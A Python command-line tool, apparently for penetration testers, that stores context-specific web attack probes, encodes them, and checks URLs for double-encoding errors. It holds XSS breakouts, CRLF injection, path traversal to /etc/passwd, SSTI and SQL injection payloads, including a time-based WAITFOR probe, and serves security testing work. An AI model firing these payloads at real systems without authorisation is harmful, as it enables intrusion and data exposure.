#!/usr/bin/env python3
"""payload_lab — payload library + encoders + encoding sanity checks.

Built because a wrong verdict in the night shift came from double URL-encoding
(%2522 instead of %22) and from payloads that did not match the sink context.

Usage:
  payload_lab.py list [--context html_attr]
  payload_lab.py encode --mode url|url2|html|attr|unicode|js|b64 --value PAYLOAD
  payload_lab.py build --context html_attr_double --target alert --marker zzq123
  payload_lab.py check --url 'https://host/?p=11%22%20onmouseover%3D%22alert(1)%22'
"""
import argparse
import base64
import json
import sys
from urllib.parse import quote

LIB = {
    "html_attr_double": [
        ('" onmouseover="alert(1)" x="', "разрыв двойного атрибута + обработчик"),
        ('"><svg onload=alert(1)>', "закрытие тега и SVG onload"),
        ('" autofocus onfocus="alert(1)', "автофокус без клика"),
        ('" style="animation-name:x" onanimationstart="alert(1)', "CSS-анимация как триггер"),
    ],
    "html_attr_single": [
        ("' onmouseover='alert(1)' x='", "разрыв одинарного атрибута"),
        ("'><img src=x onerror=alert(1)>", "закрытие тега и IMG onerror"),
    ],
    "html_text": [
        ("<img src=x onerror=alert(1)>", "базовый IMG onerror"),
        ("<svg/onload=alert(1)>", "SVG onload без кавычек"),
    ],
    "js_string": [
        ("';alert(1)//", "разрыв строки и комментарий"),
        ("\\';alert(1)//", "экранирование обратной косой"),
    ],
    "url_param": [
        ("%0d%0aSet-Cookie:cs=1", "CRLF-инъекция"),
        ("../../../../etc/passwd", "path traversal"),
        ("${7*7}", "шаблонизатор (SSTI)"),
    ],
    "sql": [
        ("' OR '1'='1", "boolean-обход"),
        ("' UNION SELECT NULL--", "union-проверка числа колонок"),
        ("'; WAITFOR DELAY '0:0:5'--", "time-based MSSQL"),
    ],
}

MODES = ("url", "url2", "html", "attr", "unicode", "js", "b64")


def encode(mode, value):
    if mode == "url":
        return quote(value, safe="")
    if mode == "url2":
        return quote(quote(value, safe=""), safe="")
    if mode == "html":
        return value.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")
    if mode == "attr":
        return (value.replace("&", "&amp;").replace('"', "&quot;")
                .replace("<", "&lt;").replace(">", "&gt;"))
    if mode == "unicode":
        return "".join("\\u%04x" % ord(c) for c in value)
    if mode == "js":
        return json.dumps(value)[1:-1]
    if mode == "b64":
        return base64.b64encode(value.encode()).decode()
    raise SystemExit("unknown mode")


def parse_url_query(url):
    if "?" not in url:
        return {}
    q = url.split("?", 1)[1].split("#", 1)[0]
    out = {}
    for part in q.split("&"):
        if "=" in part:
            k, v = part.split("=", 1)
            out.setdefault(k, []).append(v)
    return out


def check(url):
    """Report encoding anomalies that historically caused false negatives."""
    params = parse_url_query(url)
    issues = []
    stats = {}
    for k, vals in params.items():
        for v in vals:
            stats[k] = {"len": len(v), "pct": v.count("%")}
            if "%2522" in v.upper() or "%253C" in v.upper():
                issues.append(f"{k}: двойное кодирование (%25xx) — payload не дойдёт как задумано")
            if v.count("%22") > 1:
                issues.append(f"{k}: несколько %22 — проверь, сколько кавычек реально нужно")
            if "%" in v and "%25" not in v.upper():
                bad = [t for t in v.split("%")[1:] if not t[:2].isalnum()]
                if bad:
                    issues.append(f"{k}: похоже на неполное кодирование (%{bad[0][:4]})")
    print(f"params={len(params)} issues={len(issues)}")
    for k, s in stats.items():
        print(f"  {k}: len={s['len']} pct={s['pct']}")
    for i in issues:
        print("  !", i)
    return 0 if not issues else 1


def main():
    ap = argparse.ArgumentParser()
    sub = ap.add_subparsers(dest="cmd", required=True)

    p_list = sub.add_parser("list")
    p_list.add_argument("--context")

    p_enc = sub.add_parser("encode")
    p_enc.add_argument("--mode", required=True, choices=MODES)
    p_enc.add_argument("--value", required=True)

    p_build = sub.add_parser("build")
    p_build.add_argument("--context", required=True)
    p_build.add_argument("--target", default="alert")
    p_build.add_argument("--marker", default="")
    p_build.add_argument("--mode", default="url", choices=MODES)

    p_chk = sub.add_parser("check")
    p_chk.add_argument("--url", required=True)

    a = ap.parse_args()

    if a.cmd == "list":
        for ctx, items in LIB.items():
            if a.context and ctx != a.context:
                continue
            print(f"[{ctx}]")
            for payload, why in items:
                print(f"  {payload}   # {why}")
        return 0

    if a.cmd == "encode":
        print(encode(a.mode, a.value))
        return 0

    if a.cmd == "build":
        items = LIB.get(a.context)
        if not items:
            raise SystemExit(f"unknown context, available: {', '.join(LIB)}")
        for payload, why in items:
            p = payload.replace("alert(1)", f"{a.target}(1)")
            if a.marker:
                p = p.replace("alert(1)", f"alert('{a.marker}')")
            print(f"{encode(a.mode, p)}   # {why}")
        return 0

    return check(a.url)


if __name__ == "__main__":
    sys.exit(main())
